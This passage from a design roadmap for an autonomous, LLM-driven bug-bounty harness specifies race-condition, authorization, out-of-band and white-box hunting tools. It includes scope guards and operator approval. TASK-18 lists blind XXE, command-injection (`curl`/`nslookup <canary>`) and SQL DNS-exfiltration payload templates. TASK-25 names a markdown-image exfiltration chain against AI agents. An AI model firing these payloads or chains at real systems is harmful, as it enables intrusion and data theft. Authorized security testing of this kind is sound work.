  - Live dry-run vs `crAPI` with two accounts detects ≥1 real BOLA + ≥1 BFLA from crAPI's documented flaw set with complete transcripts.
- **Research References (for the implementing agent):**
  - PortSwigger **Autorize** extension (Barak Tawily) — canonical baseline/enforce-header + allow/deny/pending design we mirror: <https://github.com/PortSwigger/autorize>
  - **AuthMatrix** — predecessor access-control-matrix methodology: <https://github.com/SecurityInnovation/AuthMatrix>
  - OWASP **WSTG v4.2** access-control & IDOR procedures: <https://owasp.org/www-project-web-security-testing-guide/v42/>
  - OWASP **API Security Top 10 2023** — API01 BOLA, API02 BFLA, API03 Broken Object Property Level Manipulation (mass assignment; 2023 numbering): <https://owasp.org/www-project-api-security/>
  - PortSwigger Web Security Academy **Access Control** (bypass/mutation patterns): <https://portswigger.net/web-security/access-control>
  - OWASP **crAPI** reference app flaw list (validation target): <https://github.com/OWASP/crAPI>
  - PayloadsAllTheThings mutation lists (IDOR, method override, business logic): <https://github.com/swisskyrepo/PayloadsAllTheThings>

### `TASK-15` — Interactive HTTP Repeater (`http_replay`) & Scope-Guarded Python PoC Sandbox
- **Phase:** Phase 3
- **Depends On:** `TASK-09`
- **Goal:** Give the LLM and specialist workers the two precision tools winning agents/human hunters actually use: modify one captured request and observe the exact diff; run a 10–40 line custom Python PoC in isolation.
- **Files to Create / Modify:**
  - `harness/tools/http_repeater.py` (exposes `http_replay` + `poc_sandbox_exec` as orchestrator actions)
  - `harness/adapters/registry.py`, `harness/core/planner.py` (action wiring)
  - `harness/policy/scope_guard.py` (replay-level enforcement hooks)
  - `tests/test_http_repeater.py`, `tests/test_poc_sandbox.py`
- **Implementation Specifications:**
  1. **`http_replay`:** template = `captured_traffic` row ID; override any of method/path/query/headers/cookies/JSON body/auth-slot (A/B/anon); send via `httpx` (HTTP/1.1 + `http2=True` opt) through `ScopeGuard` + rate limiter; return structured `{status, headers, elapsed_ms, body_excerpt, body_hash}` **plus unified diff vs template baseline**; persist the fully-rendered raw request bytes with every result so any future finding has a replayable transcript; redact vault secrets from all stored/logged output.
  2. **`poc_sandbox_exec`:** run candidate Python in a **dedicated venv** (preinstalled: `httpx`, `h2`, `jwt`, `cryptography`, stdlib only otherwise), as separate subprocess with `RLIMIT_AS/CPU/NPROC`, 60s wall timeout, no inherited env except `HTTP_PROXY/HTTPS_PROXY` pointing to a **loopback egress-enforcing mitmproxy instance** whose allowlist = current scope + benchmark lab; deny direct sockets beyond that proxy (mitmproxy addon drops out-of-scope hosts) so PoCs physically cannot leave scope.
  3. Non-destructive guard: sandbox proxy rejects `POST/PUT/PATCH/DELETE` unless the PoC sets an explicit `X-BH-Allow-Write: 1` marker **and** mission config permits writes for that program (`BP-XXXX.md`).
  4. Optional hardening path (documented, not required Day-1): wrap subprocess in `nsjail` when available.
  5. Return `{stdout_tail, exception, artifacts, requests_made[]}`; every HTTP call made inside the sandbox is auto-logged to `captured_traffic` with `source="poc_sandbox"`.
- **Verification & Acceptance Criteria:**
  - Tests prove: template replay + diff correctness; out-of-scope PoC request is proxy-blocked; write verbs blocked without marker; timeout/memory limits enforced (fork-bomb & infinite-loop fixtures die cleanly).
  - Repeater transcript from a real finding replays byte-identical against `tests/lab_auth_app.py`.
- **Research References:**
  - `httpx` (HTTP/2-capable client, proxy support): <https://github.com/encode/httpx>
  - `h2` (pure-python HTTP/2 framing, PyPI): <https://pypi.org/project/h2/> · docs: <https://hyper-h2.readthedocs.io/>
  - mitmproxy addon/scripting API (egress-enforcement proxy): <https://docs.mitmproxy.org/stable/>
  - Google **nsjail** (subprocess hardening reference): <https://github.com/google/nsjail>
  - OWASP WSTG — read-only/passive testing principles: <https://owasp.org/www-project-web-security-testing-guide/v42/>

### `TASK-16` — HTTP/2 Single-Packet Concurrency (Race) Engine (`race_engine.py`)
- **Phase:** Phase 3
- **Depends On:** `TASK-15`
- **Goal:** Defeat application-level rate limits and DB row locks with **HTTP/2 single-packet attacks** (all request streams flushed as one TCP packet) against state-changing endpoints, and prove the race by before/after state diff.
- **Files to Create / Modify:**
  - `harness/tools/race_engine.py`
  - `harness/core/attack_catalog.py` (race technique entries)
  - `harness/core/coverage.py` (concurrency area wiring)
  - `tests/test_race_engine.py`
- **Implementation Specifications:**
  1. Implement PortSwigger's **single-packet attack**: on one H2 connection open N=20–50 streams via `h2` frames; send `HEADERS` + full `DATA` **minus final 1 byte** per stream; flush the final single bytes of all streams in one TCP segment; capture the exact byte layout + per-stream responses as evidence.
  2. Fallback ladder when H2 unavailable/downgraded: (a) `--http2-prior-knowledge` attempt before trusting ALPN result (CDNs frequently downgrade), (b) classic parallel last-byte / connection-pool bursts over H1.1; log negotiated protocol in every result.
  3. Target selection: endpoints from `api_graph` matching state-changing semantics (`coupon`, `redeem`, `apply`, `credit`, `invite`, `transfer`, `vote`, `reset`, `upgrade`, `claim`) + LLM proposal pass constrained to graph endpoints.
  4. **Race oracle:** deterministic `GET` read-back probe before/after (balance, coupon-usage count, quota, tier) + idempotency-key detection (if server exposes/supports `Idempotency-Key`, note it — known race defeater); success = state exceeded one-shot semantics (e.g., count>1).
  5. Budget & safety: one burst set per endpoint per wave, `BP-XXXX.md` verb/rate compliance inherited from `TASK-15` guardrails, hard kill switch when error rate >50%.
- **Verification & Acceptance Criteria:**
  - Fixture server that sleeps-before-locks reproduces a double-redeem with N=30 in tests; engine flags it via state diff; guarded endpoint stays clean (0 FP).
  - Live vs `crAPI` lab: coupon-style endpoint exercised without state corruption after rollback fixture.
- **Research References:**
  - PortSwigger research — **"Smashing the State Machine: The True Potential of Web Race Conditions"** (James Kettle, 2023; single-packet attack: headers + body-minus-last-byte pre-sent on one H2 connection, withheld END_STREAM frames flushed as one TCP packet via Nagle batching; 20–30 streams at ~1ms spread): <https://portswigger.net/research/smashing-the-state-machine>
  - PortSwigger Web Security Academy — **Race conditions** methodology & labs: <https://portswigger.net/web-security/race-conditions>
  - `h2` frame-level control (python): <https://pypi.org/project/h2/>
  - OWASP crAPI coupon/limits endpoints as built-in race targets: <https://github.com/OWASP/crAPI>

### `TASK-17` — Phase 3 Exit Gate: Auth/Logic/Concurrency Verification with 0% FP
- **Phase:** Phase 3
- **Depends On:** `TASK-08`, `TASK-13`, `TASK-14`, `TASK-15`, `TASK-16`
- **Goal:** Prove the exploitation core works on ground truth before touching live internet targets.
- **Files to Create / Modify:**
  - `tests/test_phase3_exploit_gate.py`
  - `benchmarks/scoreboard.tsv` (append Phase 3 row)
- **Implementation Specifications:**
  1. Run `harness bench --suite quick` against `crAPI`/`Juice Shop`; additionally invoke `autorize_engine` + `race_engine` + `http_replay` directly with two lab accounts.
  2. Required oracle hits: ≥1 BOLA, ≥1 BFLA, ≥1 mass-assignment, ≥1 JWT/config flaw (via `jwt_tool` path), ≥1 concurrency win, all `TIER_A`-verified with transcripts; **false positives across the full run = 0**.
  3. Record delta vs Day-0 and Phase-1 rows in `scoreboard.tsv`; file follow-up task lines for every miss instead of weakening oracles.
- **Verification & Acceptance Criteria:**
  - Gate test green; scoreboard shows monotonic capture-rate increase with FP=0; no RAM/time-budget violations in logs.
- **Research References:**
  - Validation ground truth: `benchmarks/catalog.yaml` oracles + OWASP crAPI documented flaws: <https://github.com/OWASP/crAPI>
  - XBOW benchmark methodology (oracle scoring precedent): <https://github.com/xbow-engineering/validation-benchmarks>

---

## Phase 4 — Blind Vulnerability Vision (`interactsh` OAST) & White-Box / Patch-Diff Engine

### `TASK-18` — `interactsh` Install + Correlated OAST Callback Daemon (`oast_daemon.py`)
- **Phase:** Phase 4
- **Depends On:** `TASK-15`
- **Goal:** Make blind server-side bugs visible: unique out-of-band canaries per hypothesis, automatic correlation back to `(endpoint, parameter, payload)`, and safe impact escalation.
- **Files to Create / Modify:**
  - `harness/tools/oast_daemon.py`
  - `schemas/mission.sql` (add `oast_sessions`, `oob_callback_events` tables)
  - `harness/core/onboarding.py` (install `interactsh-client` binary into `~/.tools/bin/`)
  - `harness/adapters/registry.py`, `tests/test_oast_daemon.py`
- **Implementation Specifications:**
  1. Install pinned `interactsh-client` release binary; support **self-hosted `interactsh-server`** config (wildcard DNS A record + ports 53/80/443, optionally 25) with automatic fallback to shared `oast.fun`/`oast.pro` when self-hosting is unavailable; default to self-hosted for privacy (canaries must not leak scoped hostnames to a third party).
  2. Mission-scoped OAST session API: `new_canary(hypothesis_id, endpoint_id, param, payload_type) -> <mission-tag>.<oast-domain>`; daemon polls correlation IDs and writes callback events (protocol, FQDN, source IP, raw HTTP interaction incl. headers/path) joined to the originating hypothesis.
  3. Payload generators wired into `http_repeater` templates: blind SSRF (`http://<canary>/`), blind XXE (`<!ENTITY x SYSTEM "http://<canary>/%file%">` external-entity OOB), blind SSTI canary arithmetic + OOB fetch, blind command injection (`nslookup <canary>` / `curl <canary>`), blind SQLi DNS exfil (MSSQL `xp_dirtree '\\\<canary>\%'`, MySQL `LOAD_FILE('\\\\<canary>\\x')`), and header canaries (`X-Forwarded-Host`, `Referer`, `Host`).
  4. On callback: auto-escalate to **safe impact verification** (replay with read-only proof — e.g., internal redirect status/size delta; never bulk-exfiltrate real cloud secrets), then promote to `TIER_A` with the raw interaction as evidence; store `OOBCallbackEvent -> (Endpoint, Parameter)` edges in graph.
- **Verification & Acceptance Criteria:**
  - Tests: canary generation uniqueness; a local "vulnerable" fixture performing a DNS+HTTP fetch to the canary produces a correlated event within poll window; out-of-band events from foreign missions ignored.
  - Live lab: blind-SSRF oracle on `crAPI` (documented SSRF) detected via callback, 0 FP on secure endpoints.
- **Research References:**
  - ProjectDiscovery **interactsh** (client/server architecture, self-hosting, correlation IDs): <https://github.com/projectdiscovery/interactsh> (self-host & usage docs inside README / docs site)
  - **nuclei** OAST integration (flag design worth mirroring: `-interactsh-server`, per-request correlation): <https://github.com/projectdiscovery/nuclei>
  - PortSwigger Academy — **SSRF** (blind detection & impact escalation): <https://portswigger.net/web-security/ssrf>
  - PortSwigger Academy — **XXE** (external-entity out-of-band exfiltration): <https://portswigger.net/web-security/xxe>
  - sqlmap out-of-band DNS takeover technique (prior art for blind SQLi exfil): <https://github.com/sqlmapproject/sqlmap>
  - **Canary Tokens** (unique-token correlation UX precedent): <https://canarytokens.org/>

### `TASK-19` — Automated Advisory / Patch-Diff Analyzer (`patch_diff_hunter.py`)
- **Phase:** Phase 4
- **Depends On:** `TASK-05`, `TASK-07`
- **Goal:** Turn `deep_profiler`'s stack+version inventory into **N-day candidates**: fetch advisories & upstream security commits newer than the detected version, and synthesize a safe live-verification probe per advisory.
- **Files to Create / Modify:**
  - `harness/tools/patch_diff_hunter.py`
  - `harness/core/deep_profiler.py` (emit structured `PackageVersion` graph nodes)
  - `harness/adapters/registry.py`, `schemas/mission.sql` (`advisories`, `patch_candidates`), `tests/test_patch_diff_hunter.py`
- **Implementation Specifications:**
  1. Advisory ingestion per detected component: **OSV.dev** `POST /v1/query` by package+ecosystem+version; **GitHub Security Advisories** REST (org/repo advisories + global GHSA list); **NVD API 2.0** keyword fallback; normalize all three into one `OSVAdvisory` schema (id, affected range, patched version, references).
  2. Upstream diff fetch: from advisory commit references (GitHub API `/compare/<c1>...<c2>` or shallow clone + `git log -p`); keep diffs ≤2MB (capped, stream-truncated) and extract: changed routes/templates/params + guard conditions added.
  3. **Probe synthesis (qwen3.8):** feed advisory text + patch diff → generate ≤3 candidate **non-destructive verification probes** (version-boundary GETs, harmless canary inputs that old code mishandles, timing oracles); probes execute through `http_replay` + sandbox verbs policy; backport-aware confidence model (distro builds may have backported fixes — probe success, not version match, is what promotes to `TIER_A`).
  4. WordPress plugin/theme specialization: installed-plugin version vs **WPScan API**/Patchstack advisory data; compare against plugin repo tag diffs for the exact vulnerable release.
  5. Deduplicate against `nuclei` template coverage (skip classes nuclei already proves on this host) and against previous missions' advisory results for the same program+version (duplicate fatigue).
- **Verification & Acceptance Criteria:**
  - Unit tests with recorded OSV/GHSA fixtures: correct affected/not-affected classification for version boundary cases (semver + quirky versions like `1.4.0-rc1`).
  - Live lab: point at a deliberately-old local service (e.g., pinned old Next.js/Synapse container from the benchmark lab) → pipeline produces ≥1 advisory + 1 synthesized probe that correctly confirms vulnerable-or-patched with evidence.
- **Research References:**
  - **OSV.dev** API & schema (primary advisory corpus): <https://google.github.io/osv.dev/>
  - **GitHub Security Advisories** REST API: <https://docs.github.com/en/rest/security-advisories>
  - **NVD API 2.0**: <https://nvd.nist.gov/developers/vulnerabilities>
  - `google/osv-scanner` (OSV query patterns, ecosystem mapping): <https://github.com/google/osv-scanner>
  - `intel/cve-bin-tool` (version fingerprinting techniques): <https://github.com/intel/cve-bin-tool>
  - **Patchstack** vulnerability database / reward program (WordPress-specific advisory flow): <https://patchstack.com/bug-bounty/>
  - NCC Group research hub — patch-diffing/LLM-assisted vulnerability research articles (the older "release-notes-driven research" series title could NOT be verified on nccgroup.com or Wayback — treat as nonexistent): <https://www.nccgroup.com/research/>

### `TASK-20` — White-Box OSS Bounty Skill (`/hunt-repo`) Orchestrating Semgrep + Vulnhuntr + Shannon
- **Phase:** Phase 4
- **Depends On:** `TASK-05`, `TASK-07`, `TASK-19`
- **Goal:** First-class **white-box hunt mode**: given `git_url` (+ optional `live_url`), clone → parallel static audits → deduped sink candidates → live/local verification → verifier-gated findings, aimed at Patchstack/Huntr/IBB-class programs.
- **Files to Create / Modify:**
  - `harness/tools/hunt_repo.py` + skill doc `playbooks/hunt-repo.md`
  - `harness/core/attack_catalog.py` (`/hunt-repo` entry), `harness/server/app.py` (API trigger + mission type), `tests/test_hunt_repo.py`
- **Implementation Specifications:**
  1. Shallow clone into `<mission_dir>/src/`; language/framework inventory; **parallel lanes** (bounded by scheduler/RAM): `semgrep` (registry rulesets per language + `p/security-audit`), `vulnhuntr` (routed local `qwen3.8`), and `shannon` when `live_url` provided; WordPress plugins additionally via repo tag checkout of the *installed/vulnerable* version.
  2. Sink-level **dedup & merge**: normalize candidates to `(file:line, function, sink-type, taint-source)`; union across the three engines; rank by reachability heuristics (route-mapped sinks first) + `TASK-19` advisory intersection bonus.
  3. Verification loop: top-K candidates → local Docker spin-up (compose/quickstart from repo) or authorized `live_url` → `http_replay`/`poc_sandbox_exec` proof attempts → `TASK-27` verifier queue. Unproven candidates remain `WeakSignal`, never reported.
  4. Program policy encoding: reject destructive PoC verbs, honor per-program report formats (Patchstack/Huntr/IBB disclosure rules captured as `BP-XXXX.md` fields), and **never publish/push anything** to upstream registries (typosquat publication is disqualifying per roadmap §1.1).
- **Verification & Acceptance Criteria:**
  - E2E test on a pinned vulnerable OSS fixture (small Flask/WordPress plugin with known sink): ≥1 proven candidate with file:line→live-request evidence chain; dedup verified across engines.
  - Full white-box run stays within RAM budget alongside `llama-swap` (ResourceGuard events logged, none violated).
- **Research References:**
  - **Vulnhuntr** (LLM call-graph autonomous discovery — RCE/path traversal methodology): <https://github.com/protectai/vulnhuntr> · no standalone Vulnhuntr paper exists (2506.07482 is unrelated); cite **OCCULT** (LLM offensive-cyber evaluation, 2025): <https://arxiv.org/abs/2502.15797>
  - **Shannon** (Keygraph) white-box source-to-live-exploit workflow, "no exploit no report": <https://github.com/KeygraphHQ/shannon>
  - **Semgrep** docs — registry rulesets, taint mode, CI/local CLI use: <https://semgrep.dev/docs/>
  - **CodeQL** licensing boundary (free for public OSS; commercial/private needs a license — reason we default to Semgrep): <https://codeql.github.com/>
  - **Patchstack** VP program (WordPress scope/payout/report rules): <https://patchstack.com/bug-bounty/>
  - **Huntr** (AI/ML OSS bug bounties): <https://huntr.com/>
  - **Internet Bug Bounty** (core OSS components scope model): <https://internetbugbounty.org/>

### `TASK-21` — Phase 4 Exit Gate: OOB Detection + End-to-End White-Box Run
- **Phase:** Phase 4
- **Depends On:** `TASK-18`, `TASK-20`
- **Goal:** Prove blind-vulnerability vision and white-box pipeline on ground truth.
- **Files to Create / Modify:**
  - `tests/test_phase4_gate.py`
  - `benchmarks/scoreboard.tsv` (append Phase 4 row)
- **Implementation Specifications:**
  1. Detect `crAPI`'s documented blind SSRF via `oast_daemon` correlation (self-hosted or fallback server recorded in the run metadata).
  2. Full `/hunt-repo` run against one local vulnerable OSS fixture + `patch_diff_hunter` against one deliberately-old lab service; both must terminate with verifier-gated evidence chains.
  3. Zero false positives; append scoreboard row; write `docs/tools-and-subharnesses.md` updates (OAST + patch-diff + hunt-repo operational notes).
- **Verification & Acceptance Criteria:**
  - Gate test green end-to-end; every promoted finding's transcript replays cleanly via `http_replay`.
- **Research References:**
  - interactsh self-hosting requirements (DNS/ports) — project README/docs: <https://github.com/projectdiscovery/interactsh>
  - crAPI SSRF documentation: <https://github.com/OWASP/crAPI>
  - XBOW benchmark scoring style for gate metrics: <https://github.com/xbow-engineering/validation-benchmarks>

---

## Phase 5 — Attack Knowledge Graph, Executable Blueprints, Parallel DAG Swarm & Independent Verifier

### `TASK-22` — Persistent Attack Knowledge Graph (`attack_graph.py` + `schemas/mission.sql`)
- **Phase:** Phase 5
- **Depends On:** `TASK-10`, `TASK-12`
- **Goal:** Make every discovery from any tool/sub-harness a typed, queryable fact so findings from later phases can be *connected* into chains instead of re-discovered.
- **Files to Create / Modify:**
  - `harness/core/attack_graph.py`
  - `schemas/mission.sql` (`graph_nodes`, `graph_edges` tables + indexes)
  - `harness/core/memory.py` (projection adapters from existing stores)
  - `tests/test_attack_graph.py`
- **Implementation Specifications:**
  1. Node types: `Host`, `OriginIP`, `Endpoint`, `Parameter`, `Session/Role`, `ObjectID`, `TechVersion`, `CVE`, `Secret`, `WeakSignal`, `Vulnerability`; edge types: `RESOLVES_TO`, `EXPOSES`, `REQUIRES_AUTH`, `RETURNS_ID`, `TAKES_PARAM`, `LEAKS`, `CHAINS_INTO`. SQLite adjacency with `(type, key)` natural keys and idempotent upserts; every node/edge carries provenance (`tool_id`, `evidence_ids`, `observed_at`, `mission_id`) in PROV-style attribution discipline: <https://www.w3.org/TR/prov-overview/>.
  2. Projection adapters (built as producers exist): `api_graph`→`Endpoint/Parameter`; `captured_traffic`→`RETURNS_ID`/`TAKES_PARAM` extraction; `authz_matrix` (`TASK-14`)→`WeakSignal`; OAST callback events (`TASK-18`)→`LEAKS`; `deep_profiler` inventory→`TechVersion/CVE`. Each adapter is idempotent and re-runnable.
  3. Query API for the Coordinator: bounded recursive-CTE path queries (max depth 6, row cap) such as `Endpoint ->RETURNS_ID-> ObjectID <-TAKES_PARAM- Endpoint` (IDOR chain candidates); workers receive only query results as structured JSON — the whole graph never enters LLM context.
  4. Graph is append-mostly (event-sourcing discipline for facts); corrections add superseding edges with `supersedes` pointer rather than mutating history.
- **Verification & Acceptance Criteria:**
  - Unit tests: idempotent upsert, provenance completeness, path-query correctness on fixture graphs, depth/row caps enforced.
  - Integration: after a benchmark run, graph contains cross-tool chains (e.g., JS-extracted endpoint → parameter → authz WeakSignal) that no single tool produced alone.
- **Research References:**
  - **W3C PROV** (provenance model for graph attribution): <https://www.w3.org/TR/prov-overview/>
  - **MulVAL** (logic-program attack-graph composition — academic precedent for `CHAINS_INTO` reasoning; original Cornell page is offline, cite a maintained mirror, verify before report: search "MulVAL attack graph implementation github")
  - Martin Fowler — **Event Sourcing** (append-only fact store pattern): <https://martinfowler.com/eaaDev/EventSourcing.html>

### `TASK-23` — Typed Tool-to-Tool & Harness-to-Harness Composition Registry (`composition_registry.py`)
- **Phase:** Phase 5
- **Depends On:** `TASK-22`
- **Goal:** Every tool/sub-harness declares typed input/output contracts so discoveries from Tool A automatically become structured inputs to Tool B and Sub-Harness C (roadmap Pillar 2).
- **Files to Create / Modify:**
  - `harness/core/composition_registry.py`
  - `harness/adapters/registry.py` (contract declaration API for existing tools)
  - `schemas/contracts/*.schema.json` (per-tool I/O contracts)
  - `tests/test_composition_registry.py`
- **Implementation Specifications:**
  1. Contracts are **JSON Schema 2020-12** documents binding tool I/O to graph node/edge types (e.g., `autorize_engine` consumes `Endpoint+Session/Role`, emits `WeakSignal`; `oast_daemon` consumes `Parameter+payload_type`, emits `LEAKS` edges). Registry validates producer output before graph write; malformed tool output is rejected with a typed error, never silently absorbed.
  2. Resolution API: `find_consumers(fact)` for automatic propagation; `find_combinable_signals()` returning WeakSignal sets that match chain triggers (`TASK-25`) — the substrate for the Chaining Pass (`TASK-26`).
  3. Contract compatibility check at startup: mission refuses to start with version-skewed contracts (producer schema newer than consumer support) instead of half-working.
- **Verification & Acceptance Criteria:**
  - Tests: validation rejects malformed producer output; propagation test shows a `TechVersion` fact auto-feeds the Stack-to-White-Box chain input; version-skew refusal path exercised.
- **Research References:**
  - JSON Schema 2020-12 (contract language): <https://json-schema.org/>
  - Anthropic — **Building Effective Agents** (structured composition over free-form chaining): <https://www.anthropic.com/engineering/building-effective-agents>
  - **Airflow** XCom/dependency semantics (typed inter-task data reference): <https://airflow.apache.org/docs/>

### `TASK-24` — Machine-Readable Assessment Blueprints (`playbooks/blueprints/*.yaml`) + Blueprint Engine
- **Phase:** Phase 5
- **Depends On:** `TASK-23`
- **Goal:** Encode every high-ROI attack class from the UI Attack Types tab as an executable blueprint — exact `trigger_conditions`, ordered `pipeline_stages`, deterministic `verification_oracle`, `chain_exits` — zero improvisation.
- **Files to Create / Modify:**
  - `playbooks/blueprints/*.yaml` (one per attack class)
  - `harness/core/blueprint_engine.py` (loader, validator, stage executor)
  - `schemas/blueprint.schema.json`
  - `harness/core/attack_catalog.py` (catalog ↔ blueprint binding)
  - `tests/test_blueprint_engine.py`
- **Implementation Specifications:**
  1. Blueprint YAML: `trigger_conditions` (graph predicates, e.g. `Endpoint.tier=auth && TechVersion.exists`), ordered `pipeline_stages` (tool id + input bindings from graph node fields via `TASK-23` contracts + escalation tier), deterministic `verification_oracle` (probe template + pass predicate executed through `http_replay`), `chain_exits` (blueprint ids to hop on specific verdicts). Schema-validated at load; invalid blueprint aborts mission start, never silently skipped.
  2. Author blueprints for all current Attack Types tab entries (recon, JS-RE, authz/BOLA/BFLA, JWT, schema fuzz, race, OAST-blind, patch-diff, white-box, AI/agentic stub, auth-protocols stub).
  3. Execution semantics: stages are transactions; each emits graph facts; oracle-stage transcript is mandatory for any `WeakSignal → Vulnerability` promotion.
- **Verification & Acceptance Criteria:**
  - Every Attack Types UI entry resolves to a blueprint id; malformed YAML fixtures rejected by schema; running `frontend-to-authorization` blueprint on `tests/lab_auth_app.py` yields the same verdict as the hand-driven TASK-14 flow.
- **Research References:**
  - **nuclei** template DSL (industry-proven declarative check format — mirror for oracle stages): <https://nuclei.projectdiscovery.io/templating-guide/>
  - **Sigma** rule format (declarative detection YAML precedent): <https://github.com/SigmaHQ/sigma>
  - Anthropic — Building Effective Agents (workflow prompts vs free agents): <https://www.anthropic.com/engineering/building-effective-agents>

### `TASK-25` — Multi-Stage Chain Templates (`playbooks/chains/*.yaml`) + Chain Synthesis Pass
- **Phase:** Phase 5
- **Depends On:** `TASK-24`
- **Goal:** Author the 6 roadmap chain templates and an automatic synthesis pass so combinable weak signals are escalated into full high-severity multi-step chains without hand-driving.
- **Files to Create / Modify:**
  - `playbooks/chains/*.yaml` (6 templates)
  - `harness/core/chain_synthesis.py` (invoked by DAG Coordinator after each wave)
  - `tests/test_chain_synthesis.py`
- **Implementation Specifications:**
  1. The 6 templates (roadmap §3 Pillar 4): **Frontend-to-Authorization** (sourcemap-extracted route → autorize matrix), **Edge-to-Internal** (new subdomain/SSRF candidate → OAST canary + IMDSv2-style internal probe per AWS docs), **Stack-to-White-Box** (`TechVersion/CVE` node → `/hunt-repo` + `patch_diff_hunter`), **Identity/Session** (JWT/cookie weakness → auth-protocol blueprint `TASK-31`), **State-Machine/Concurrency** (state-changing endpoint → race burst `TASK-16`), **OOB/Agentic** (agent URL-fetch/render → OAST markdown-image exfil).
  2. Each chain YAML: graph-pattern `trigger` (consumed from `find_combinable_signals()`), ordered blueprint stages with cross-stage bindings, single terminal `verification_oracle` proving the **whole path** (not just the last hop).
  3. Synthesis pass runs after every DAG wave; enqueues matching chain runs automatically; chain attempts and verdicts written back to graph as `CHAINS_INTO` edges + `WeakSignal` promotions.
- **Verification & Acceptance Criteria:**
  - Fixture graph with planted combinable signals auto-triggers ≥2 chain runs; terminal oracle transcript proves the full path; non-matching signals produce zero chain noise.
- **Research References:**
  - AWS **EC2 IMDSv2** (token-gated metadata endpoint — correct Edge-to-Internal probe semantics): <https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service-v2.html>
  - Anthropic — **multi-agent research system** (orchestrator decomposing into subtasks): <https://www.anthropic.com/engineering/built-multi-agent-research-system>
  - **LangGraph** (state-machine chain semantics reference): <https://github.com/langchain-ai/langgraph>
  - PortSwigger SSRF (internal-path chain target class): <https://portswigger.net/web-security/ssrf>

### `TASK-26` — 4-Lane Parallel DAG Scheduler & Short-Lived Specialist Workers (`dag_scheduler.py`)
- **Phase:** Phase 5
- **Depends On:** `TASK-24`, `TASK-25`
- **Goal:** Replace the monolithic 120-step single-context loop with Coordinator + DAG Scheduler + short-lived specialist workers on dual-`qwen3.8` (up to 4 concurrent slots), eliminating context drift and confirmation bias.
- **Files to Create / Modify:**
  - `harness/core/dag_scheduler.py`, `harness/core/worker_pool.py`
  - `harness/core/planner.py` (legacy loop retired behind flag)
  - `harness/core/resource_guard.py` (scheduler-aware pre-flight)
  - `schemas/mission.sql` (`dag_runs`, `dag_stage_states`)
  - `tests/test_dag_scheduler.py`
- **Implementation Specifications:**
  1. Lanes per roadmap Phase 5: L1 recon/crawler/JS-RE (`qwen3.8` #1 slot 1), L2 auth/BOLA/BFLA/logic/race (#1 slot 2), L3 schema fuzz/OAST/repeater (`-2` slot 1), L4 sub-harnesses + chain synthesis (`-2` slot 2). Each worker: fresh context seeded **only** with its blueprint stage + graph query results, hard cap 5–15 turns.
  2. DAG from blueprint stage dependencies (input bindings via `TASK-23` contracts); asyncio execution; llama-swap lane pinning to `qwen3.8-flash-next-uncensored` / `qwen3.8-flash-next-uncensored-2`; ResourceGuard pre-flight (no spawn that would break the llama-swap RAM budget); heartbeat, clock caps, zombie reap; **Chaining Pass** (`TASK-25`) scheduled after every wave completion.
  3. Deterministic resume: stage states persisted; `kill -9` restart resumes mid-wave; all worker output flows exclusively through graph/registry writes — workers never talk to each other (Coordinator owns dot-connecting).
  4. Sub-harness lanes wrap CLI sub-harnesses as stages with the same caps and the `TASK-28` bucket.
- **Verification & Acceptance Criteria:**
  - Fault injection: killed worker reaped + requeued exactly once; resume after crash completes wave; both llama-swap instances concurrently active with 0 ResourceGuard violations; wave throughput ≥2.5× legacy sequential loop on benchmark suite.
- **Research References:**
  - Anthropic — **How we built our multi-agent research system**: <https://www.anthropic.com/engineering/built-multi-agent-research-system>
  - AutoGPT single-loop failure analysis (context drift justification): <https://arxiv.org/abs/2305.11738>
  - **LangGraph** (DAG agent orchestration prior art): <https://github.com/langchain-ai/langgraph>
  - Python **asyncio** (scheduler primitives): <https://docs.python.org/3/library/asyncio.html>

### `TASK-27` — Independent Adversarial PoC Verifier (`poc_verifier.py` — "No Reproducible PoC, No Report")
- **Phase:** Phase 5
- **Depends On:** `TASK-15`, `TASK-22`
- **Goal:** Fresh-context skeptical verifier that replays every candidate PoC, enforces differential proof, scores realistically, and gates `TIER_A` promotion + report writing.
- **Files to Create / Modify:**
  - `harness/core/poc_verifier.py`
  - `harness/core/scoring.py` (CVSS v4.0 + Bounty Qualification Score)
  - `schemas/mission.sql` (`verifier_runs`, `finding_scores`)
  - `reports/REP-XXXX.md` writer integration, `tests/test_poc_verifier.py`
- **Implementation Specifications:**
  1. Intake rule: standalone reproducible PoC required (raw HTTP transcript / `curl` / pinned Python sandbox script); missing/non-replayable → rejected at intake, never queued.
  2. Verifier worker = **zero shared history with the finder** (separate worker instance, preferably the other `qwen3.8` slot); replays via `http_replay`; requires **differential proof** (baseline-vs-test or Account-A-vs-B deltas); rejects soft-404 / generic-500 / out-of-scope asset / excluded class per `BP-XXXX.md`.
  3. Scoring: realistic **CVSS v4.0** vector + **Bounty Qualification Score 0–100** (impact class × auth boundary crossed × data sensitivity × program payout history from `BP-XXXX.md`); jailbreak-without-impact findings capped low.
  4. Only `CONFIRMED` findings promote to `TIER_A` and write `reports/REP-XXXX.md`; external submission still requires operator approval (gate unchanged).
- **Verification & Acceptance Criteria:**
  - Red-team fixture suite: planted soft-404, out-of-scope host, and stale transcript all rejected; genuine planted BOLA passes; verifier decision + evidence diff auditable in `verifier_runs`.
- **Research References:**
  - **CVSS v4.0** specification: <https://www.first.org/cvss/v4.0/specification-document>
  - **Bugcrowd VRT** (finding taxonomy for exclusion mapping): <https://bugcrowd.com/vulnerability-rating-taxonomy>
  - XBOW **validation-benchmarks** (independent-judge harness design): <https://github.com/xbow-engineering/validation-benchmarks>
  - Anthropic multi-agent system (role separation): <https://www.anthropic.com/engineering/built-multi-agent-research-system>

### `TASK-28` — Per-Program Policy & Global RPS Token-Bucket Enforcer (`rate_and_rules.py`)
- **Phase:** Phase 5
- **Depends On:** `TASK-09`, `TASK-15`
- **Goal:** Parse exact program rules from `BP-XXXX.md` and enforce one global token bucket + header/policy compliance across every emitter so the harness never gets banned or disqualified.
- **Files to Create / Modify:**
  - `harness/policy/rate_and_rules.py`
  - `harness/policy/scope_guard.py` (required-header injection)
  - `harness/adapters/*` (sub-harness outbound wired through egress proxy bucket)
  - `tests/test_rate_and_rules.py`
- **Implementation Specifications:**
  1. Parser extracts `max_rps` (e.g. Allegro `5 req/s`), required headers (`X-Bug-Bounty`, custom `User-Agent`), staging-only restrictions, `no_noisy_scanners` flag, allowed verbs/paths into structured per-program policy.
  2. **Global token bucket**: in-process asyncio path native; CLI/sub-harness traffic constrained at the loopback mitmproxy egress (TASK-15 proxy gains a bucket stage) — nothing bypasses; burst ≤ bucket size; `429/Retry-After` honored with adaptive backoff.
